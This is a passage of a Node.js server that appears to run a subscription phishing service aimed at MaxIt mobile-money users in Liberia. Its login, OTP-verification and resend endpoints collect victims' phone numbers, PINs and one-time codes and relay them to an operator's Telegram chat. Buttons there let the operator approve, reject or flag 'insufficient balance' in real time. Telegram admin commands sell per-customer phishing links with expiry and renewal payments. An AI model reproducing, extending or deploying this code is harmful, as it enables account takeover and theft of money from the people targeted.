    else if (/^\d+$/.test(daysOrPerm) && parts.length > 2) { name = parts.slice(1, -1).join(' '); expiresAt = addDays(new Date(), parseInt(daysOrPerm)); }
    else { name = parts.slice(1).join(' '); expiresAt = addDays(new Date(), EXPIRY_DAYS); }

    if (!name) { await sendTg(chatId, `❌ Name required.`); return; }
    if ([...users.values()].find(u => u.chatId === String(newChatId))) { await sendTg(chatId, `❌ Chat ID already registered.`); return; }

    const id = genId();
    if (!id) { await sendTg(chatId, `❌ No slots available.`); return; }

    const u = {
      id, name, chatId: newChatId, source: 'admin',
      logins: new Map(), otps: new Map(), dupeCache: new Map(),
      expiresAt, warned: false, paid: true,
    };
    users.set(id, u);
    sortUsers();
    const persisted = await saveUserToDB(u);
    const num = decodeId(id);
    const link = ROOT_LINK ? `${ROOT_LINK}/${id}` : '';

    await sendTg(chatId, `✅ Added [<code>${id}</code>#${num}] ${sanitize(name)}\n🔗 <code>${link}</code>\n📅 ${expiresAt ? fmtDate(expiresAt) : 'Permanent'}\n💾 ${persisted ? '✅' : '❌'}`);
    await sendTg(newChatId, [
      `🎉 <b>Added to MaxIt Liberia!</b>`,
      ``,
      `🔗 <code>${link}</code>`,
      `📅 ${expiresAt ? fmtDate(expiresAt) : 'Permanent'}`,
      ``,
      `/mylink anytime`,
    ].join('\n'));
    return;
  }

  // ─── /assignuser <slot> <chatId> <name> [days|permanent] ───
  if (text.startsWith('/assignuser ')) {
    const parts = text.slice(12).trim().split(/\s+/);
    if (parts.length < 3) { await sendTg(chatId, `Usage: /assignuser &lt;slot&gt; &lt;chatId&gt; &lt;name&gt; [days|permanent]`); return; }
    const slot = parts[0].toLowerCase(), newChatId = parts[1];
    if (!/^[a-z]{2}$/.test(slot)) { await sendTg(chatId, `❌ Invalid slot.`); return; }
    if (users.has(slot)) { await sendTg(chatId, `❌ Slot <code>${slot}</code> occupied.`); return; }
    if ([...users.values()].find(u => u.chatId === newChatId)) { await sendTg(chatId, `❌ Chat ID already registered.`); return; }

    let daysOrPerm = parts[parts.length - 1];
    let name, expiresAt;
    if (/^permanent$/i.test(daysOrPerm)) { name = parts.slice(2, -1).join(' '); expiresAt = null; }
    else if (/^\d+$/.test(daysOrPerm) && parts.length > 3) { name = parts.slice(2, -1).join(' '); expiresAt = addDays(new Date(), parseInt(daysOrPerm)); }
    else { name = parts.slice(2).join(' '); expiresAt = addDays(new Date(), EXPIRY_DAYS); }
    if (!name) { await sendTg(chatId, `❌ Name required.`); return; }

    const u = {
      id: slot, name, chatId: newChatId, source: 'admin',
      logins: new Map(), otps: new Map(), dupeCache: new Map(),
      expiresAt, warned: false, paid: true,
    };
    users.set(slot, u);
    sortUsers();
    const persisted = await saveUserToDB(u);
    const link = ROOT_LINK ? `${ROOT_LINK}/${slot}` : '';

    await sendTg(chatId, `✅ Assigned [<code>${slot}</code>] ${sanitize(name)}\n🔗 <code>${link}</code>\n💾 ${persisted ? '✅' : '❌'}`);
    await sendTg(newChatId, `🎉 <b>Added!</b>\n\n🔗 <code>${link}</code>\n📅 ${expiresAt ? fmtDate(expiresAt) : 'Permanent'}\n\n/mylink`);
    return;
  }

  // ─── /removeuser <id> ───
  if (text.startsWith('/removeuser ')) {
    const id = text.split(' ')[1];
    if (!id) { await sendTg(chatId, `Usage: /removeuser &lt;slot&gt;`); return; }
    const u = users.get(id);
    if (!u) { await sendTg(chatId, `❌ Not found.`); return; }
    if (u.source === 'env') { await sendTg(chatId, `⚠️ Env user — remove from environment variables.`); return; }
    users.delete(id);
    pendingPayments.delete(u.chatId);
    pendingRenewals.delete(u.chatId);
    try { await UserModel.deleteOne({ userId: id }); } catch (_) {}
    await sendTg(chatId, `✅ Removed ${sanitize(u.name)} [${id}]`);
    return;
  }

  // ─── /extend <id> <days> ───
  if (text.startsWith('/extend ') && !text.startsWith('/extendall')) {
    const parts = text.split(' ');
    const id = parts[1], days = parseInt(parts[2]);
    if (!id || isNaN(days)) { await sendTg(chatId, `Usage: /extend &lt;slot&gt; &lt;days&gt;`); return; }
    const u = users.get(id);
    if (!u) { await sendTg(chatId, `❌ Not found.`); return; }
    if (!u.expiresAt) { await sendTg(chatId, `♾️ Already permanent.`); return; }
    const base = isExpired(u.expiresAt) ? new Date() : new Date(u.expiresAt);
    u.expiresAt = addDays(base, days);
    u.warned = false;
    await saveUserToDB(u);
    await sendTg(chatId, `✅ +${days}d → ${fmtDate(u.expiresAt)}`);
    return;
  }

  // ─── /extendall <days> ───
  if (text.startsWith('/extendall ')) {
    const days = parseInt(text.split(' ')[1]);
    if (isNaN(days) || days < 1) { await sendTg(chatId, `Usage: /extendall &lt;days&gt;`); return; }
    const targets = [...users.values()].filter(u => u.expiresAt);
    let s = 0, f = 0;
    for (const u of targets) {
      try {
        const base = isExpired(u.expiresAt) ? new Date() : new Date(u.expiresAt);
        u.expiresAt = addDays(base, days);
        u.warned = false;
        (await saveUserToDB(u)) ? s++ : f++;
      } catch (_) { f++; }
    }
    await sendTg(chatId, `✅ <b>Extend All</b> ➕ ${days}d ✅ ${s}${f ? ` ❌ ${f}` : ''}`);
    return;
  }

  // ─── /reduceall <days> — WARNING ───
  if (text.startsWith('/reduceall ') && !text.startsWith('/reduceallconfirm')) {
    const days = parseInt(text.split(' ')[1]);
    if (isNaN(days) || days < 1) { await sendTg(chatId, `Usage: /reduceall &lt;days&gt;`); return; }
    const targets = [...users.values()].filter(u => u.expiresAt);
    const wouldExp = targets.filter(u => daysUntil(u.expiresAt) - days <= 0);
    if (wouldExp.length) {
      const names = wouldExp.map(u => `• ${sanitize(u.name)} [<code>${u.id}</code>] (${daysUntil(u.expiresAt)}d left)`).join('\n');
      await sendTg(chatId, `⚠️ Will expire ${wouldExp.length} user(s):\n\n${names}\n\nSend <code>/reduceallconfirm ${days}</code> to proceed.`);
      return;
    }
    let s = 0, f = 0;
    for (const u of targets) {
      try { u.expiresAt = addDays(new Date(u.expiresAt), -days); u.warned = false; await saveUserToDB(u); s++; } catch (_) { f++; }
    }
    await sendTg(chatId, `✅ <b>Reduce All</b> ➖ ${days}d ✅ ${s}`);
    return;
  }

  // ─── /reduceallconfirm <days> ───
  if (text.startsWith('/reduceallconfirm ')) {
    const days = parseInt(text.split(' ')[1]);
    if (isNaN(days) || days < 1) { await sendTg(chatId, `Usage: /reduceallconfirm &lt;days&gt;`); return; }
    const targets = [...users.values()].filter(u => u.expiresAt);
    let s = 0, f = 0, exp = 0;
    for (const u of targets) {
      try {
        const wasBefore = !isExpired(u.expiresAt);
        u.expiresAt = addDays(new Date(u.expiresAt), -days);
        u.warned = false;
        if (wasBefore && isExpired(u.expiresAt)) {
          exp++;
          sendTg(u.chatId, `⚠️ <b>Subscription Expired</b>\n\nYour link has been deactivated.\n\nPay <b>${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\nThen /start.`).catch(() => {});
        }
        await saveUserToDB(u); s++;
      } catch (_) { f++; }
    }
    await sendTg(chatId, `✅ <b>Reduce All (Confirmed)</b>\n\n➖ ${days}d ✅ ${s} ⚠️ ${exp} expired${f ? ` ❌ ${f}` : ''}`);
    return;
  }

  // ─── /revoke <id> ───
  if (text.startsWith('/revoke ')) {
    const id = text.split(' ')[1];
    if (!id) return;
    const u = users.get(id);
    if (!u) { await sendTg(chatId, `❌ Not found.`); return; }
    u.expiresAt = new Date(Date.now() - 60000);
    u.warned = false;
    await saveUserToDB(u);
    await sendTg(chatId, `✅ Revoked <b>${sanitize(u.name)}</b> [<code>${u.id}</code>]`);
    await sendTg(u.chatId, `⚠️ <b>Subscription Expired</b>\n\nYour link has been deactivated.\n\nPay <b>${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\nThen /start.`);
    return;
  }

  // ─── /permanent <id> ───
  if (text.startsWith('/permanent ')) {
    const id = text.split(' ')[1];
    if (!id) return;
    const u = users.get(id);
    if (!u) { await sendTg(chatId, `❌ Not found.`); return; }
    u.expiresAt = null;
    u.warned = false;
    await saveUserToDB(u);
    await sendTg(chatId, `✅ ${sanitize(u.name)} permanent.`);
    return;
  }

  // ─── /broadcast <message> ───
  if (text.startsWith('/broadcast ')) {
    const message = text.slice(11).trim();
    if (!message) { await sendTg(chatId, `Usage: /broadcast &lt;message&gt;`); return; }
    let s = 0, f = 0;
    for (const u of users.values()) { const r = await sendTg(u.chatId, `📢 <b>Announcement</b>\n\n${sanitize(message)}`); r.success ? s++ : f++; }
    await sendTg(chatId, `✅ Sent ${s}, failed ${f}`);
    return;
  }

  // ─── Unknown ───
  if (text.startsWith('/')) {
    await sendTg(chatId, `❓ Unknown command. /adminhelp`);
  }
};

// ============================================
// MIDDLEWARE — RESOLVE USER
// ============================================
const resolveUser = (req, res, next) => {
  const { userId } = req.params;
  const user = users.get(userId);
  if (!user) return res.status(404).json({ success: false, message: 'User not found' });
  req.user = user;
  next();
};

// ============================================
// API ROUTES (UNTOUCHED — login flow)
// ============================================
app.post('/api/:userId/check-user-status', resolveUser, (req, res) => {
  const u = req.user;
  res.json({ success: true, hasActiveSession: false, userId: u.id, name: u.name });
});

app.post('/api/:userId/login', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;

  const { phoneNumber, pin, provider, package: pkg, timestamp } = req.body;
  if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
  const pv = validatePhoneNumber(phoneNumber);
  if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const pinV = validatePin(pin);
  if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

  const requestKey = `login-${phoneNumber}-${pin}`;
  if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'Login sent (cached)', requiresApproval: true });

  const loginKey = `${phoneNumber}-${pin}`;
  u.logins.set(loginKey, { timestamp: Date.now(), approved: false, rejected: false, expired: false, provider: 'maxit', phoneNumber });

  const message = fmtLoginMessage(u, { phoneNumber, pin, provider, pkg, timestamp: timestamp || Date.now() });
  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Allow to Proceed', callback_data: `login_proceed_${phoneNumber}_${pin}` }],
      [{ text: '❌ Invalid Information', callback_data: `login_invalid_${phoneNumber}_${pin}` }],
    ],
  };

  const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (result.success) res.json({ success: true, message: 'Login sent — waiting for approval', requiresApproval: true });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

app.post('/api/:userId/check-login-approval', resolveUser, (req, res) => {
  const { phoneNumber, pin } = req.body;
  if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const pinV = validatePin(pin); if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

  const loginKey = `${phoneNumber}-${pin}`;
  const loginData = req.user.logins.get(loginKey);

  if (!loginData) return res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for admin' });
  if (Date.now() - loginData.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, approved: false, rejected: true, expired: true, rejectionReason: 'timeout', message: 'Session expired' });
  if (loginData.approved) return res.json({ success: true, approved: true, rejected: false, expired: false, message: 'Login approved' });
  if (loginData.rejected) return res.json({ success: true, approved: false, rejected: true, expired: false, rejectionReason: loginData.rejectionReason || 'invalid', message: 'Invalid credentials' });
  res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for approval' });
});

app.post('/api/:userId/verify-otp', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;

  const { phoneNumber, otp, provider, package: pkg, timestamp } = req.body;
  if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const ov = validateOtp(otp); if (!ov.valid) return res.status(400).json({ success: false, message: ov.error });

  const requestKey = `otp-${phoneNumber}-${otp}`;
  if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'OTP sent (cached)' });

  const otpHash = crypto.createHash('md5').update(otp).digest('hex').substring(0, 8);
  const verificationKey = `${phoneNumber}-${otp}`;
  u.otps.set(verificationKey, { status: 'pending', timestamp: Date.now(), expired: false, otpHash, provider: 'maxit', phoneNumber });

  const message = fmtOtpMessage(u, { phoneNumber, otp, provider, pkg, timestamp: timestamp || Date.now() });
  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Correct (PIN + OTP)', callback_data: `otp_correct_${otpHash}` }],
      [
        { text: '❌ Wrong Code', callback_data: `otp_wrong_${otpHash}` },
        { text: '⚠️ Wrong PIN', callback_data: `otp_wrongpin_${otpHash}` },
      ],
      [{ text: '💰 Insufficient Balance', callback_data: `otp_insufficient_${otpHash}` }],
    ],
  };

  const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (result.success) res.json({ success: true, message: 'OTP sent successfully' });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

app.post('/api/:userId/check-otp-status', resolveUser, (req, res) => {
  const { phoneNumber, otp } = req.body;
  if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

  const verificationKey = `${phoneNumber}-${otp}`;
  const v = req.user.otps.get(verificationKey);

  if (!v) return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
  if (Date.now() - v.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', message: 'Session expired' });

  if (v.status === 'approved') { req.user.otps.delete(verificationKey); return res.json({ success: true, status: 'approved', message: 'Everything correct' }); }
  if (v.status === 'rejected') { req.user.otps.delete(verificationKey); return res.json({ success: true, status: 'rejected', message: 'OTP code is wrong' }); }
  if (v.status === 'wrong_pin') { req.user.otps.delete(verificationKey); return res.json({ success: true, status: 'wrong_pin', message: 'PIN is wrong' }); }
  if (v.status === 'insufficient') { req.user.otps.delete(verificationKey); return res.json({ success: true, status: 'insufficient', message: 'Insufficient balance' }); }
  if (v.status === 'timeout') return res.json({ success: true, status: 'timeout', message: 'Session expired' });

  res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
});

app.post('/api/:userId/resend-otp', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;
  const { phoneNumber, provider, timestamp } = req.body;
  if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone number required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const { number } = formatPhoneNumber(phoneNumber);
  const result = await sendTg(u.chatId,
    `🔄 <b>${sanitize(u.name)} — RESEND REQUEST</b>\n\n${networkEmoji()} <b>${networkName()}</b>\n📱 <code>${number}</code>\n⏰ ${fmtDate(timestamp || Date.now())}`
  );
  if (result.success) res.json({ success: true, message: 'Resend notification sent' });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// ============================================
// EXPIRY CHECK
// ============================================
const runExpiryCheck = async () => {
  for (const u of users.values()) {
    if (!u.expiresAt) continue;
    const d = daysUntil(u.expiresAt);
    if (d <= 0 && !u.paid) {
      log.info(`User ${u.id} (${u.name}) expired`);
    } else if (d > 0 && d <= CFG.WARNING_DAYS && !u.warned && bot) {
      u.warned = true;
      await saveUserToDB(u);
      await sendTg(u.chatId, `⏰ <b>Expiring in ${d}d</b> (${fmtDate(u.expiresAt)})\n\nPay ${RENEWAL_AMOUNT} then /start`);
    }
  }
};

// ─── Health check ───
app.get('/api/health', (req, res) => {
  res.json({ success: true, status: 'ok', users: users.size, timestamp: Date.now() });
});

// ============================================
// 404 / ERROR (AFTER webhook route)
// ============================================
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found' }));
app.use((err, req, res, next) => { log.error('Error:', err.message); res.status(500).json({ success: false, error: 'Internal error' }); });

// ============================================
// START SERVER
// ============================================
let server;
const startServer = async () => {
  loadEnvUsers();
  await connectDB();
  await loadUsersFromDB();
  sortUsers();
  await loadStateFromDB();

  await new Promise((r) => {
    server = app.listen(PORT, () => {
      console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
      console.log(`🇱🇷 MaxIt Liberia — port ${PORT}`);
      console.log(`🤖 Mode: webhook`);
      console.log(`🔗 ${WEBHOOK_URL || '(not set)'}`);
      console.log(`👥 Users: ${users.size}`);
      console.log(`💰 Reg: ${PAYMENT_AMOUNT} | Renew: ${RENEWAL_AMOUNT}`);
      console.log(`📅 ${EXPIRY_DAYS}d | Warn: ${CFG.WARNING_DAYS}d`);
      users.forEach((u) => {
        console.log(`   [${u.id}] ${u.name} (${u.source}) ${u.expiresAt ? fmtDate(u.expiresAt) : 'permanent'}`);
      });
      console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
      r();
    });
  });

  await initBot().catch((e) => log.error('Bot init:', e.message));
  setTimeout(runExpiryCheck, 5000);
  setInterval(runExpiryCheck, CFG.EXPIRY_CHECK_INTERVAL);
};

startServer().catch((e) => { log.error('Fatal:', e.message); process.exit(1); });

const shutdown = async (sig) => {
  shuttingDown = true;
  markShutdown();
  log.info(`${sig} — shutting down...`);
  if (server) server.close();
  if (bot) {
    if (sig === 'SIGINT') { try { await bot.deleteWebHook(); } catch (_) {} }
    clearBotListeners();
    bot = null;
  }
  if (sig === 'SIGINT') { try { require('mongoose').connection.close(); } catch (_) {} }
  process.exit(0);
};

process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('uncaughtException', (e) => log.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => log.error('Unhandled:', r));
